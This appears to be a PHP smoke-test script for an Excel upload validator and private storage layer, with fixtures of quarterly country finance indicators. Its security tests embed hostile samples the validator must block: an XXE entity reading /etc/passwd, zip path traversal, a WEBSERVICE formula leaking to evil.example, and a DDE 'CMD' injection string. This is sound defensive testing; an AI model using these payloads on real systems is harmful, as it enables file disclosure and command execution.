<?php
/**
 * Isolated unit & fixture smoke tests for XLS-02 (XLSX Reader, Validator, Private Storage, Multisite 403 Guard).
 *
 * Run: php bin/smoke-excel-validate.php
 */

if (PHP_SAPI !== 'cli') {
    exit(1);
}

require_once __DIR__ . '/../includes/services/class-dashd-xlsx-reader.php';
require_once __DIR__ . '/../includes/services/class-dashd-excel-storage.php';
require_once __DIR__ . '/../includes/services/class-dashd-excel-validator.php';

$passed = 0;
$failed = 0;

function dashd_test_assert($cond, $label) {
    global $passed, $failed;
    if ($cond) {
        $passed++;
    } else {
        $failed++;
        fwrite(STDERR, "FAIL: {$label}\n");
    }
}

/**
 * Helper to build a minimal valid OOXML .xlsx file on disk for fixture testing.
 *
 * @param array<string,string> $sheet_xml_by_name  ['SheetName' => '<sheetData>...</sheetData>']
 * @param string[]             $shared_strings
 * @param array<string,string> $extra_entries
 * @return string Path to temp .xlsx file
 */
function dashd_build_fixture_xlsx(array $sheet_xml_by_name, array $shared_strings = [], array $extra_entries = []) {
    $path = tempnam(sys_get_temp_dir(), 'dashd_fix_') . '.xlsx';
    $zip = new ZipArchive();
    if ($zip->open($path, ZipArchive::CREATE | ZipArchive::OVERWRITE) !== true) {
        throw new RuntimeException('Could not create fixture xlsx');
    }

    $zip->addFromString('[Content_Types].xml', '<?xml version="1.0" encoding="UTF-8"?>'
        . '<Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types">'
        . '<Default Extension="rels" ContentType="application/vnd.openxmlformats-package.relationships+xml"/>'
        . '<Default Extension="xml" ContentType="application/xml"/>'
        . '</Types>');
    $zip->addFromString('_rels/.rels', '<?xml version="1.0" encoding="UTF-8"?>'
        . '<Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships">'
        . '<Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/officeDocument" Target="xl/workbook.xml"/>'
        . '</Relationships>');

    $sheets_xml = '';
    $rels_xml = '';
    $idx = 0;
    foreach ($sheet_xml_by_name as $name => $sheet_data_xml) {
        $idx++;
        $rid = 'rId' . $idx;
        $escaped_name = htmlspecialchars($name, ENT_XML1 | ENT_QUOTES, 'UTF-8');
        $sheets_xml .= "<sheet name=\"{$escaped_name}\" sheetId=\"{$idx}\" r:id=\"{$rid}\"/>";
        $rels_xml .= "<Relationship Id=\"{$rid}\" Type=\"http://schemas.openxmlformats.org/officeDocument/2006/relationships/worksheet\" Target=\"worksheets/sheet{$idx}.xml\"/>";
        $ws = '<?xml version="1.0" encoding="UTF-8"?>'
            . '<worksheet xmlns="http://schemas.openxmlformats.org/spreadsheetml/2006/main">'
            . $sheet_data_xml
            . '</worksheet>';
        $zip->addFromString("xl/worksheets/sheet{$idx}.xml", $ws);
    }

    if (!empty($shared_strings)) {
        $sst = '<?xml version="1.0" encoding="UTF-8"?>'
            . '<sst xmlns="http://schemas.openxmlformats.org/spreadsheetml/2006/main" count="' . count($shared_strings) . '" uniqueCount="' . count($shared_strings) . '">';
        foreach ($shared_strings as $str) {
            $sst .= '<si><t>' . htmlspecialchars($str, ENT_XML1 | ENT_QUOTES, 'UTF-8') . '</t></si>';
        }
        $sst .= '</sst>';
        $zip->addFromString('xl/sharedStrings.xml', $sst);
    }

    $wb = '<?xml version="1.0" encoding="UTF-8"?>'
        . '<workbook xmlns="http://schemas.openxmlformats.org/spreadsheetml/2006/main" xmlns:r="http://schemas.openxmlformats.org/officeDocument/2006/relationships">'
        . '<sheets>' . $sheets_xml . '</sheets>'
        . '</workbook>';
    $rels = '<?xml version="1.0" encoding="UTF-8"?>'
        . '<Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships">'
        . $rels_xml
        . '</Relationships>';

    $zip->addFromString('xl/workbook.xml', $wb);
    $zip->addFromString('xl/_rels/workbook.xml.rels', $rels);

    foreach ($extra_entries as $entry_name => $content) {
        $zip->addFromString($entry_name, $content);
    }

    $zip->close();
    return $path;
}

function dashd_inline_cell($ref, $text) {
    return '<c r="' . $ref . '" t="inlineStr"><is><t>' . htmlspecialchars($text, ENT_XML1 | ENT_QUOTES, 'UTF-8') . '</t></is></c>';
}

function dashd_num_cell($ref, $num) {
    return '<c r="' . $ref . '"><v>' . $num . '</v></c>';
}

/**
 * Build a complete valid Fact Sheet Total Q1 2026 sheetData XML with customizable cell overrides.
 */
function dashd_fact_sheet_xml(array $opts = []) {
    $title = array_key_exists('title', $opts) ? $opts['title'] : 'Fact Sheet Total Q1 2026';
    $countries = $opts['countries'] ?? ['Armenia', 'Azerbaijan', 'Georgia', 'Moldova', 'Ukraine'];
    $rows = $opts['rows'] ?? [
        ['Committed', [80862835.0, 6985842.0, 240417689.82, 202500000.0, 888640000.0]],
        ['Committed since 2022', [59741821.0, 6985842.0, 52341827.05, 67500000.0, 753500000.0]],
        ['Number of PFIs', [8, 1, 6, 5, 12]],
        ['MSMEs Financed', [0, 25, 642, 618, 4372]], // Explicit numeric 0 for Armenia!
        ['N° of Projects', [413, 25, 613, 623, 5446]],
        ['Co2 emssions avoided', [8338.26, 117.74, 51048.18, 56034.56, 99332.04]],
        ['Energy savings GJ', [176209.74, 3160.14, 1541880.04, 540786.73, 1716601.40]],
        ['Energy to houselholds', [6798, 122, 59487, 20864, 66227]],
        ['Jobs sustained', [12196, 1172, 36688, 29119, 182782]],
        ['Investment Incentives paid', [4488294.18, 254987.30, 22826264.15, 22470778.96, 62802222.49]],
    ];
    $cell_overrides = $opts['cell_overrides'] ?? [];

    $xml = '<sheetData>';
    if ($title !== null) {
        $xml .= '<row r="3">' . dashd_inline_cell('A3', $title) . '</row>';
    }
    $xml .= '<row r="4">';
    foreach ($countries as $idx => $country) {
        $col = DashD_Xlsx_Reader::index_to_col_letters($idx + 2);
        $xml .= dashd_inline_cell($col . '4', $country);
    }
    $xml .= '</row>';

    $r = 5;
    foreach ($rows as $row_def) {
        $label = $row_def[0];
        $vals = $row_def[1];
        $xml .= '<row r="' . $r . '">';
        if ($label !== null) {
            $xml .= dashd_inline_cell('A' . $r, $label);
        }
        foreach ($vals as $idx => $val) {
            $ref = DashD_Xlsx_Reader::index_to_col_letters($idx + 2) . $r;
            if (array_key_exists($ref, $cell_overrides)) {
                if ($cell_overrides[$ref] !== null) {
                    $xml .= $cell_overrides[$ref];
                }
                continue;
            }
            $xml .= dashd_num_cell($ref, $val);
        }
        $xml .= '</row>';
        $r++;
    }

    $xml .= '</sheetData>';
    return $xml;
}

$cleanup_files = [];
$cleanup_dirs = [];

try {
    // 1. Valid client-style Fact Sheet Total with Azerbaijan ignored, typo aliases, and explicit numeric 0.
    $f1 = dashd_build_fixture_xlsx(['Лист1' => dashd_fact_sheet_xml()]);
    $cleanup_files[] = $f1;
    $r1 = DashD_Excel_Validator::validate_file($f1);
    dashd_test_assert($r1['valid'] === true, 'Valid Fact Sheet Total passes validation');
    dashd_test_assert(empty($r1['errors']), 'Valid file produces zero errors');
    dashd_test_assert(empty($r1['warnings']), 'Valid file with known ignored rows produces zero warnings');
    dashd_test_assert(($r1['meta']['data_year'] ?? null) === 2026 && ($r1['meta']['data_quarter'] ?? null) === 'Q1', 'Detects Q1 2026 period');
    dashd_test_assert(($r1['meta']['sheet_name'] ?? '') === 'Лист1', 'Handles non-ASCII sheet name Лист1');
    dashd_test_assert(count($r1['mapped_countries']) === 4 && !in_array('Azerbaijan', $r1['mapped_countries'], true), 'Maps exactly 4 active countries and excludes Azerbaijan');
    dashd_test_assert(in_array('Azerbaijan', $r1['ignored_countries'], true), 'Records Azerbaijan as ignored country');
    dashd_test_assert(count($r1['records']) === 28, 'Produces exactly 28 records (7 indicators x 4 countries)');
    dashd_test_assert(($r1['meta']['cell_stats']['zero'] ?? 0) === 1, 'Counts explicit numeric 0 accurately');
    dashd_test_assert(($r1['meta']['cell_stats']['empty'] ?? 0) === 0 && ($r1['meta']['cell_stats']['missing'] ?? 0) === 0, 'Zero is not counted as empty or missing');

    // Verify numeric 0 record value & flags.
    $msme_am = null;
    foreach ($r1['records'] as $rec) {
        if ($rec['indicator_name'] === 'MSMEs Supported' && $rec['country_name'] === 'Armenia') {
            $msme_am = $rec;
        }
    }
    dashd_test_assert($msme_am !== null && $msme_am['cumulative_value'] === 0.0 && $msme_am['is_zero'] === true, 'MSMEs Supported Armenia preserves exact numeric 0.0');

    // 2. Strict distinction between 0, empty cell, and missing cell (sheet + row + cell reported).
    $f2 = dashd_build_fixture_xlsx([
        'Q1_Data' => dashd_fact_sheet_xml([
            'cell_overrides' => [
                'B5' => dashd_num_cell('B5', '0'),              // Armenia Committed = explicit 0 (valid)
                'D5' => '<c r="D5" t="inlineStr"><is><t>   </t></is></c>', // Georgia Committed = empty cell (error)
                'E5' => null,                                   // Moldova Committed = missing cell (error)
            ],
        ]),
    ]);
    $cleanup_files[] = $f2;
    $r2 = DashD_Excel_Validator::validate_file($f2);
    dashd_test_assert($r2['valid'] === false, 'Empty and missing cells fail validation');
    dashd_test_assert(($r2['meta']['cell_stats']['zero'] ?? 0) === 2, 'Two explicit zeros (B5 and B8) accepted');
    dashd_test_assert(($r2['meta']['cell_stats']['empty'] ?? 0) === 1, 'Empty cell D5 tracked separately');
    dashd_test_assert(($r2['meta']['cell_stats']['missing'] ?? 0) === 1, 'Missing cell E5 tracked separately');
    $codes2 = array_column($r2['errors'], 'code');
    dashd_test_assert(in_array('empty_cell', $codes2, true) && in_array('missing_cell', $codes2, true), 'Reports distinct empty_cell and missing_cell error codes');
    $d5_err = array_values(array_filter($r2['errors'], static function ($e) { return ($e['cell'] ?? '') === 'D5'; }));
    $e5_err = array_values(array_filter($r2['errors'], static function ($e) { return ($e['cell'] ?? '') === 'E5'; }));
    dashd_test_assert(!empty($d5_err) && $d5_err[0]['sheet'] === 'Q1_Data' && $d5_err[0]['row'] === 5, 'Empty cell reports exact sheet Q1_Data and row 5');
    dashd_test_assert(!empty($e5_err) && $e5_err[0]['sheet'] === 'Q1_Data' && $e5_err[0]['row'] === 5, 'Missing cell reports exact sheet Q1_Data and row 5');

    // 3. Formulas: cached numeric succeeds, uncached formula & formula error fail with sheet/row/cell.
    $f3 = dashd_build_fixture_xlsx([
        'Formulas' => dashd_fact_sheet_xml([
            'cell_overrides' => [
                'B5' => '<c r="B5"><f>SUM(B1:B2)</f><v>123456.78</v></c>', // cached numeric formula -> valid
                'D5' => '<c r="D5"><f>SUM(D1:D2)</f></c>',                 // uncached formula -> error
                'E5' => '<c r="E5" t="e"><f>1/0</f><v>#DIV/0!</v></c>',    // formula error -> error
                'F5' => dashd_inline_cell('F5', 'N/A'),                    // non-numeric text -> error
                'F8' => dashd_inline_cell('F8', '4 372,00 €'),             // formatted numeric string -> valid
            ],
        ]),
    ]);
    $cleanup_files[] = $f3;
    $r3 = DashD_Excel_Validator::validate_file($f3);
    dashd_test_assert($r3['valid'] === false, 'Uncached formula, #DIV/0!, and N/A text fail validation');
    dashd_test_assert(($r3['meta']['cell_stats']['from_formula'] ?? 0) === 1, 'Counts cached formula cell');
    $codes3 = array_column($r3['errors'], 'code');
    dashd_test_assert(in_array('formula_uncached', $codes3, true), 'Detects uncached formula');
    dashd_test_assert(in_array('formula_error', $codes3, true), 'Detects #DIV/0! formula error');
    dashd_test_assert(in_array('invalid_number', $codes3, true), 'Rejects N/A text instead of coercing to 0');
    $am_comm = array_values(array_filter($r3['records'], static function ($rec) { return $rec['cell_ref'] === 'B5'; }));
    $ua_msme = array_values(array_filter($r3['records'], static function ($rec) { return $rec['cell_ref'] === 'F8'; }));
    dashd_test_assert(!empty($am_comm) && $am_comm[0]['cumulative_value'] === 123456.78 && $am_comm[0]['from_formula'] === true, 'Reads cached numeric formula value accurately');
    dashd_test_assert(!empty($ua_msme) && $ua_msme[0]['cumulative_value'] === 4372.0, 'Parses formatted European currency string cleanly');

    // 4. Structural errors: missing period, missing country, duplicate indicator, unknown row warning.
    $f4 = dashd_build_fixture_xlsx([
        'Broken' => dashd_fact_sheet_xml([
            'title' => 'Quarterly Report without period',
            'countries' => ['Armenia', 'Azerbaijan', 'Georgia', 'Ukraine'], // Moldova missing!
            'rows' => [
                ['Committed', [1, 2, 3, 4]],
                ['Committed', [5, 6, 7, 8]], // duplicate!
                ['Surprise Extra Metric', [9, 10, 11, 12]], // unknown warning!
                ['MSMEs Financed', [1, 2, 3, 4]],
                ['N° of Projects', [1, 2, 3, 4]],
                ['Co2 emssions avoided', [1, 2, 3, 4]],
                ['Energy savings GJ', [1, 2, 3, 4]],
                ['Jobs sustained', [1, 2, 3, 4]],
                // Investment Incentives paid missing!
            ],
        ]),
    ]);
    $cleanup_files[] = $f4;
    $r4 = DashD_Excel_Validator::validate_file($f4);
    dashd_test_assert($r4['valid'] === false, 'Structurally broken workbook fails validation');
    $codes4 = array_column($r4['errors'], 'code');
    dashd_test_assert(in_array('period_not_found', $codes4, true), 'Detects missing period header');
    dashd_test_assert(in_array('missing_country_column', $codes4, true), 'Detects missing required country column');
    dashd_test_assert(in_array('duplicate_indicator_row', $codes4, true), 'Detects duplicate indicator row');
    dashd_test_assert(in_array('missing_indicator_row', $codes4, true), 'Detects missing required indicator row');
    $warn_codes4 = array_column($r4['warnings'], 'code');
    dashd_test_assert(in_array('unknown_indicator_row', $warn_codes4, true), 'Surfaces unknown extra row as warning');

    // 5. Security guardrails: non-ZIP signature, size limit, XXE DOCTYPE, zip path traversal.
    $bad_sig = tempnam(sys_get_temp_dir(), 'dashd_bad_') . '.xlsx';
    file_put_contents($bad_sig, 'not a zip file at all');
    $cleanup_files[] = $bad_sig;
    $r_bad_sig = DashD_Excel_Validator::validate_file($bad_sig);
    dashd_test_assert(!$r_bad_sig['valid'] && ($r_bad_sig['errors'][0]['code'] ?? '') === 'invalid_xlsx_signature', 'Rejects non-ZIP file');

    $r_too_big = DashD_Excel_Validator::validate_file($f1, ['reader_options' => ['max_file_bytes' => 1024]]);
    dashd_test_assert(!$r_too_big['valid'] && ($r_too_big['errors'][0]['code'] ?? '') === 'file_too_large', 'Enforces max_file_bytes limit');

    $xxe_path = dashd_build_fixture_xlsx(['Sheet1' => '<sheetData/>']);
    $cleanup_files[] = $xxe_path;
    $z = new ZipArchive();
    $z->open($xxe_path);
    $z->addFromString('xl/workbook.xml', '<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><workbook/>');
    $z->close();
    $r_xxe = DashD_Excel_Validator::validate_file($xxe_path);
    dashd_test_assert(!$r_xxe['valid'] && ($r_xxe['errors'][0]['code'] ?? '') === 'invalid_workbook_xml', 'Blocks XML DOCTYPE / XXE payload');

    $trav_path = dashd_build_fixture_xlsx(['Sheet1' => '<sheetData/>'], [], ['../evil.txt' => 'oops']);
    $cleanup_files[] = $trav_path;
    $r_trav = DashD_Excel_Validator::validate_file($trav_path);
    dashd_test_assert(!$r_trav['valid'] && ($r_trav['errors'][0]['code'] ?? '') === 'zip_unsafe_path', 'Blocks ZIP path traversal entries');

    // 5b. Multi-sheet first-sheet-only rule: Sheet 1 valid + extra sheets ignored; Sheet 1 missing table fails!
    $f_multi_ok = dashd_build_fixture_xlsx([
        'MainSheet' => dashd_fact_sheet_xml(['title' => 'Fact Sheet Total Q2 2026']),
        'Notes' => '<sheetData><row r="1">' . dashd_inline_cell('A1', 'Internal Notes') . '</row></sheetData>',
        'OldArchive' => dashd_fact_sheet_xml(['title' => 'Fact Sheet Total Q1 2025']),
    ], [], ['xl/printerSettings/printerSettings1.bin' => 'benign-printer-settings']);
    $cleanup_files[] = $f_multi_ok;
    $r_multi_ok = DashD_Excel_Validator::validate_file($f_multi_ok);
    dashd_test_assert($r_multi_ok['valid'] === true, 'Multi-sheet workbook with valid Sheet 1 passes validation (benign printerSettings allowed)');
    dashd_test_assert(($r_multi_ok['meta']['sheet_name'] ?? '') === 'MainSheet' && ($r_multi_ok['meta']['period_label'] ?? '') === 'Q2 2026', 'Reads ONLY first worksheet MainSheet (Q2 2026)');
    dashd_test_assert(($r_multi_ok['meta']['ignored_sheets'] ?? []) === ['Notes', 'OldArchive'], 'Lists ignored extra sheets accurately');
    dashd_test_assert(in_array('extra_sheets_ignored', array_column($r_multi_ok['warnings'], 'code'), true), 'Emits extra_sheets_ignored warning for multi-sheet workbook');

    $f_multi_bad = dashd_build_fixture_xlsx([
        'CoverPage' => '<sheetData><row r="1">' . dashd_inline_cell('A1', 'Cover Page Only') . '</row></sheetData>',
        'RealData' => dashd_fact_sheet_xml(['title' => 'Fact Sheet Total Q2 2026']),
    ]);
    $cleanup_files[] = $f_multi_bad;
    $r_multi_bad = DashD_Excel_Validator::validate_file($f_multi_bad);
    dashd_test_assert($r_multi_bad['valid'] === false && ($r_multi_bad['errors'][0]['code'] ?? '') === 'table_not_found_first_sheet', 'Fails when Fact Sheet Total is on Sheet 2 instead of Sheet 1');

    // 5c. Deep Excel security scanner: macros, XLM macrosheets, ActiveX, embedded EXE, external links, DDE/malicious formulas, legacy OLE2 binary.
    $ole_bin = tempnam(sys_get_temp_dir(), 'dashd_ole_') . '.xlsx';
    file_put_contents($ole_bin, "\xD0\xCF\x11\xE0\xA1\xB1\x1A\xE1legacy-xls-payload");
    $cleanup_files[] = $ole_bin;
    $r_ole = DashD_Excel_Validator::validate_file($ole_bin);
    dashd_test_assert(!$r_ole['valid'] && ($r_ole['errors'][0]['code'] ?? '') === 'security_legacy_binary' && ($r_ole['errors'][0]['severity'] ?? '') === 'security', 'Blocks legacy OLE2 binary .xls disguised as .xlsx');

    $vba_path = dashd_build_fixture_xlsx(['Sheet1' => dashd_fact_sheet_xml()], [], ['xl/vbaProject.bin' => 'vba-binary']);
    $cleanup_files[] = $vba_path;
    $r_vba = DashD_Excel_Validator::validate_file($vba_path);
    dashd_test_assert(!$r_vba['valid'] && ($r_vba['errors'][0]['code'] ?? '') === 'security_macros_detected' && ($r_vba['errors'][0]['severity'] ?? '') === 'security', 'Blocks hidden xl/vbaProject.bin macros');

    $xlm_path = dashd_build_fixture_xlsx(['Sheet1' => dashd_fact_sheet_xml()], [], ['xl/macrosheets/sheet1.xml' => '<macrosheet/>']);
    $cleanup_files[] = $xlm_path;
    $r_xlm = DashD_Excel_Validator::validate_file($xlm_path);
    dashd_test_assert(!$r_xlm['valid'] && ($r_xlm['errors'][0]['code'] ?? '') === 'security_macros_detected', 'Blocks Excel 4.0 XLM macrosheets');

    $activex_path = dashd_build_fixture_xlsx(['Sheet1' => dashd_fact_sheet_xml()], [], ['xl/activeX/activeX1.xml' => '<ax/>']);
    $cleanup_files[] = $activex_path;
    $r_ax = DashD_Excel_Validator::validate_file($activex_path);
    dashd_test_assert(!$r_ax['valid'] && ($r_ax['errors'][0]['code'] ?? '') === 'security_embedded_objects', 'Blocks ActiveX controls');

    $embed_path = dashd_build_fixture_xlsx(['Sheet1' => dashd_fact_sheet_xml()], [], ['xl/embeddings/dropper.exe' => 'MZ']);
    $cleanup_files[] = $embed_path;
    $r_emb = DashD_Excel_Validator::validate_file($embed_path);
    dashd_test_assert(!$r_emb['valid'] && ($r_emb['errors'][0]['code'] ?? '') === 'security_embedded_objects', 'Blocks embedded executable objects');

    $extlink_path = dashd_build_fixture_xlsx(['Sheet1' => dashd_fact_sheet_xml()], [], ['xl/externalLinks/externalLink1.xml' => '<externalLink/>']);
    $cleanup_files[] = $extlink_path;
    $r_ext = DashD_Excel_Validator::validate_file($extlink_path);
    dashd_test_assert(!$r_ext['valid'] && ($r_ext['errors'][0]['code'] ?? '') === 'security_external_links', 'Blocks external workbook links');

    $extrel_path = dashd_build_fixture_xlsx(['Sheet1' => dashd_fact_sheet_xml()], [], [
        'xl/worksheets/_rels/sheet1.xml.rels' => '<?xml version="1.0"?><Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships"><Relationship Id="rId9" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/hyperlink" Target="file:///etc/passwd" TargetMode="External"/></Relationships>',
    ]);
    $cleanup_files[] = $extrel_path;
    $r_extrel = DashD_Excel_Validator::validate_file($extrel_path);
    dashd_test_assert(!$r_extrel['valid'] && ($r_extrel['errors'][0]['code'] ?? '') === 'security_external_links', 'Blocks external relationship targets in .rels');

    $dde_formula_path = dashd_build_fixture_xlsx([
        'Sheet1' => dashd_fact_sheet_xml([
            'cell_overrides' => [
                'B5' => '<c r="B5"><f>WEBSERVICE("http://evil.example/leak")</f><v>100</v></c>',
            ],
        ]),
    ]);
    $cleanup_files[] = $dde_formula_path;
    $r_dde = DashD_Excel_Validator::validate_file($dde_formula_path);
    dashd_test_assert(!$r_dde['valid'] && ($r_dde['errors'][0]['code'] ?? '') === 'security_dangerous_formula', 'Blocks WEBSERVICE() formula exfiltration');

    $dde_str_path = dashd_build_fixture_xlsx([
        'Sheet1' => dashd_fact_sheet_xml([
            'cell_overrides' => [
                'F5' => dashd_inline_cell('F5', "=CMD|' /C calc'!A0"),
            ],
        ]),
    ]);
    $cleanup_files[] = $dde_str_path;
    $r_dde_str = DashD_Excel_Validator::validate_file($dde_str_path);
    dashd_test_assert(!$r_dde_str['valid'] && ($r_dde_str['errors'][0]['code'] ?? '') === 'security_dangerous_formula', 'Blocks DDE command injection string payload');

    // 6. Private upload storage: .htaccess + web.config + index.php + PHP 403 guard wrapper + round-trip.
    $storage_dir = sys_get_temp_dir() . '/dashd_excel_priv_' . bin2hex(random_bytes(6));
    $cleanup_dirs[] = $storage_dir;

    $bad_macro_ext = DashD_Excel_Storage::store_xlsx($f1, 'report.xlsm', 5242880, $storage_dir);
    dashd_test_assert(empty($bad_macro_ext['ok']) && ($bad_macro_ext['error_code'] ?? '') === 'security_macro_extension', 'Storage explicitly blocks .xlsm macro extension');

    $bad_ext = DashD_Excel_Storage::store_xlsx($f1, 'report.csv', 5242880, $storage_dir);
    dashd_test_assert(empty($bad_ext['ok']) && ($bad_ext['error_code'] ?? '') === 'invalid_extension', 'Storage rejects non-.xlsx extension');

    $stored = DashD_Excel_Storage::store_xlsx($f1, 'Data-2026-Q1.xlsx', 5242880, $storage_dir);
    dashd_test_assert(!empty($stored['ok']) && !empty($stored['token']), 'Storage saves valid .xlsx privately');
    dashd_test_assert(is_file($storage_dir . '/.htaccess') && is_file($storage_dir . '/web.config') && is_file($storage_dir . '/index.php'), 'Storage creates .htaccess, web.config, and index.php guards');
    $raw_stored = file_get_contents($stored['stored_path']);
    dashd_test_assert(strpos($raw_stored, DashD_Excel_Storage::GUARD_PREFIX) === 0, 'Stored file is wrapped with PHP 403 exit guard');

    $roundtrip = DashD_Excel_Storage::with_readable_xlsx($stored['token'], static function ($tmp_path) {
        return DashD_Excel_Validator::validate_file($tmp_path);
    }, $storage_dir);
    dashd_test_assert(!empty($roundtrip['ok']) && !empty($roundtrip['result']['valid']), 'Round-trip read from guarded private storage validates cleanly');
    dashd_test_assert(DashD_Excel_Storage::delete_token($stored['token'], $storage_dir) === true, 'delete_token removes stored file');
    dashd_test_assert(!file_exists($stored['stored_path']), 'Stored file is deleted after cleanup');

    // 7. Multisite 403 guard registration check (static source verification).
    $net_code = file_get_contents(__DIR__ . '/../includes/network-storage.php');
    dashd_test_assert(strpos($net_code, "'dashd_excel_validate'") !== false && strpos($net_code, "'dashd_excel_save_mapping'") !== false, 'Excel admin_post handlers registered in dashd_register_shared_data_guards()');

    // 8. Optional check against real client Q1 2026 file if present in local workspace/env.
    $real_xlsx = getenv('DASHD_TEST_REAL_XLSX');
    if (is_string($real_xlsx) && $real_xlsx !== '' && is_file($real_xlsx)) {
        $r_real = DashD_Excel_Validator::validate_file($real_xlsx);
        dashd_test_assert($r_real['valid'] === true, 'Real client Data-2026-Q1.xlsx passes validation with zero errors');
        dashd_test_assert(($r_real['meta']['period_label'] ?? '') === 'Q1 2026', 'Real client file detects Q1 2026');
        dashd_test_assert(count($r_real['records']) === 28, 'Real client file extracts all 28 mapped cumulative values');
        dashd_test_assert(in_array('Azerbaijan', $r_real['ignored_countries'], true), 'Real client file ignores Azerbaijan');
    }
} finally {
    foreach ($cleanup_files as $f) {
        if (is_file($f)) {
            @unlink($f);
        }
    }
    foreach ($cleanup_dirs as $d) {
        if (is_dir($d)) {
            foreach (glob($d . '/{,.}[!.,!..]*', GLOB_BRACE) ?: [] as $entry) {
                @unlink($entry);
            }
            @rmdir($d);
        }
    }
}

echo "Excel validation smoke tests: {$passed} passed, {$failed} failed.\n";
exit($failed > 0 ? 1 : 0);
